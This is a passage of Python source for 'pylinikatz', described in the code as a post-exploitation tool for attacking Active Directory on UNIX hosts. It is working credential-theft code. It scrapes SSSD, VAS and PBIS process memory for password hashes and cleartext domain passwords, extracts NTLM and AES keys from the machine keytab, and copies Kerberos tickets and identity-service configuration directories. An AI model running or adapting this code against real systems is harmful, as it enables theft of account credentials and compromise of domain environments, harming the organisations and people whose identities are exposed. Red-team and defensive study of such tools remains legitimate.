        msg_err("cannot open %s: %s" % (mem_path, exc))
        return chunks
    with mem:
        for line in maps:
            fields = line.split()
            if len(fields) < 5:
                continue
            pathname = fields[5] if len(fields) > 5 else ""
            if pathname not in ("", "[heap]", "[stack]"):
                continue
            if "r" not in fields[1]:
                continue
            start_s, _, end_s = fields[0].partition("-")
            start, end = int(start_s, 16), int(end_s, 16)
            size = end - start
            if size <= 0 or size > MAX_REGION_SIZE:
                continue
            try:
                mem.seek(start)
                data = mem.read(size)
            except (OSError, ValueError):
                continue              # region vanished, not readable, ...
            if data:
                chunks.append(data)
    return chunks


def extract_strings(data):
    return PRINTABLE_STRING_RE.findall(data)


def hunt_hashes(strings):
    """Unique strings containing a '$6$' hash (strings | egrep | sort | uniq)."""
    return sorted(set(s for s in strings if b"$6$" in s))


def hunt_passwords(strings):
    """(uid, password) pairs: password sits two strings after a mkstemp
    template like '<uid>_XXXXXX' left in memory by sssd's krb5_child."""
    results = []
    for index, string in enumerate(strings):
        found = MEM_PASSWD_RE.search(string)
        if not found:
            continue
        if index + 2 < len(strings):
            results.append((int(found.group(0)[:10]), strings[index + 2]))
    return results


def username_for_uid(uid):
    """Account owning /tmp/krb5cc_<uid>*, taken from its ccache."""
    tickets = sorted(p for p in glob.glob("/tmp/krb5cc_%d*" % uid)
                     if os.path.isfile(p))
    if not tickets:
        return ""
    try:
        principal, _creds = parse_ccache(tickets[0])
        return principal.split("@")[0]
    except Exception:
        return ""


def collect_process_strings(pid):
    strings = []
    for chunk in read_process_memory(pid):
        strings.extend(extract_strings(chunk))
    return strings


def dump_sssd_process(pid):
    strings = collect_process_strings(pid)

    hash_lines = hunt_hashes(strings)
    if hash_lines:
        msg_in(GREEN, BOLD, "[+] Hash(es) found !")
        for line in hash_lines:
            if len(line) == 106:
                found = SHA512_CRYPT_RE.search(line)
                if found:
                    msg_in(YELLOW, NORMAL,
                           "  " + found.group(0).decode("ascii"))
    print()

    for uid, password in hunt_passwords(strings):
        msg_in(GREEN, BOLD, "[+] Clear password(s) found !")
        msg_in_raw(WHITE, NORMAL, "  Account :\t")
        msg_in(RED, BOLD, username_for_uid(uid))
        msg_in_raw(WHITE, NORMAL, "  Password :\t")
        msg_in(RED, BOLD, password.decode("utf-8", "replace"))
        msg_in_raw(WHITE, NORMAL, "  Domain UID :")
        msg_in(YELLOW, BOLD, str(uid))
        print()


def dump_generic_process(pid):
    strings = collect_process_strings(pid)
    for line in sorted(set(s for s in strings
                           if b"MAPI" in s or b"$6$" in s)):
        print(line.decode("utf-8", "replace"))


def dump_memory():
    section("Memory Dump", 25)
    print()
    sssd_pids = process_list("sss")
    for pid in sssd_pids:
        msg_group("SSSD processes dump")
        msg_sub("Dumping %s (%d)" % (process_comm(pid), pid))
        dump_sssd_process(pid)
    print()
    for pattern, title, group in (("vasd", "VAS processes dump",
                                   dump_generic_process),
                                  ("lwsmd|lw-", "PBIS processes",
                                   dump_generic_process)):
        pids = process_list(pattern)
        if not pids:
            continue
        msg_group(title)
        for pid in pids:
            msg_sub("Dumping %s (%d)" % (process_comm(pid), pid))
            group(pid)
        print()


# ---------------------------------------------------------------------------
# Keytab hash extraction (/etc/krb5.keytab)
# ---------------------------------------------------------------------------

def dump_keytab_section():
    path = "/etc/krb5.keytab"
    if not os.path.isfile(path):
        return
    section("Keytab hash dump", 30)
    print()
    try:
        entries = parse_keytab(path)
    except Exception as exc:
        msg_err("cannot parse %s: %s" % (path, exc))
        entries = []
    account, domain, ntlm, aes128, aes256 = keytab_machine_info(entries)
    pair("Account :", account, GREEN)
    pair("Domain :", "@" + domain, CYAN)
    print()
    pair("NTLM hash :", ntlm, RED)
    pair("AES-128 key :", aes128, RED)
    pair("AES-256 key :", aes256, RED)
    print()
    if SAVE_TICKETS:
        msg("[+] Adding machine keytab to /kerberos", GREEN)
        steal_paths([path], "kerberos_tickets")
    print()


# ---------------------------------------------------------------------------
# -c/--conf-files: local copy of the AD client configuration files
# ---------------------------------------------------------------------------

CONF_GROUPS = (
    ("FreeIPA", ("/run/ipa/ccaches", "/var/lib/dirsrv", "/etc/dirsrv",
                 "/var/lib/softhsm", "/etc/pki", "/etc/ipa")),
    ("SSSD", ("/var/lib/sss", "/etc/sssd")),
    ("VAS", ("/var/opt/quest", "/etc/opt/quest")),
    ("PBIS", ("/var/lib/pbis", "/etc/pbis")),
    ("Samba", ("/var/lib/samba", "/var/cache/samba", "/etc/samba")),
    ("Kerberos", ("/etc/krb5.conf",)),
)


def dump_config_files():
    section("Configuration copy", 32)
    print()
    for name, paths in CONF_GROUPS:
        if name == "Kerberos":
            msg_info("Collecting Kerberos configuration file")
        else:
            msg_info("Collecting %s configuration files" % name)
        steal_paths(paths, "config", show_ls=True)
        print()


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------

def date_stamp():
    return time.strftime("%d-%m-%Y_%H-%M-%S")


def usage():
    print_banner()
    sys.stdout.write(
        "Usage : ./pylinikatz.py [OPTION]\n"
        "        [-c --conf-files] : Create a local backup of configuration files\n"
        "        [--hash-output=<filename>] : Sets hashes file output to the "
        "selected name\n"
        "        [-n --no-file] : Removes file creation\n"
        "        [-k --kerberos-tickets] : Save kerberos tickets in %s/kerberos\n"
        "        [-h --help] : Print this ;)\n\n"
        % ("pylinikatz." + date_stamp()))
    sys.stdout.flush()


def parse_args(argv):
    parser = argparse.ArgumentParser(
        prog="pylinikatz.py", add_help=False,
        description="Post-exploitation tool to attack AD on UNIX "
                    "(pure Python rewrite of LinikatzV2).")
    parser.add_argument("-c", "--conf-files", action="store_true",
                        help="create a local backup of configuration files")
    parser.add_argument("--hash-output", metavar="<filename>",
                        default=HASHES_FILE,
                        help="set the hashes output file name "
                             "(default: %s)" % HASHES_FILE)
    parser.add_argument("-n", "--no-file", action="store_true",
                        help="remove file creation")
    parser.add_argument("-k", "--kerberos-tickets", action="store_true",
                        help="save kerberos tickets in the output directory")
    parser.add_argument("-h", "--help", action="store_true",
                        help="print usage")
    return parser.parse_args(argv)


def main(argv=None):
    global OUTDIR, HASHES_FILE, NO_FILE, SAVE_TICKETS

    args = parse_args(sys.argv[1:] if argv is None else argv)
    if args.help:
        usage()
        return 0

    OUTDIR = "pylinikatz." + date_stamp()
    HASHES_FILE = args.hash_output
    NO_FILE = args.no_file
    SAVE_TICKETS = args.kerberos_tickets

    print_banner()

    conf_output = args.conf_files
    if NO_FILE:
        # (kept from the original script)
        print("I'm in!")
        print("%d %d" % (1 if conf_output else 0,
                         1 if SAVE_TICKETS else 0))
        conf_output = False
        SAVE_TICKETS = False

    if hasattr(os, "getuid") and os.getuid() > 0:
        msg_err("This program must be run as root")
        return 1337

    if conf_output:
        dump_config_files()
    dump_samba()
    dump_sssd_hashes()
    dump_vas_hashes()
    dump_machine_tickets()
    dump_user_tickets()
    dump_kcm_tickets()
    dump_memory()
    dump_keytab_section()
    return 0


if __name__ == "__main__":
    sys.exit(main())
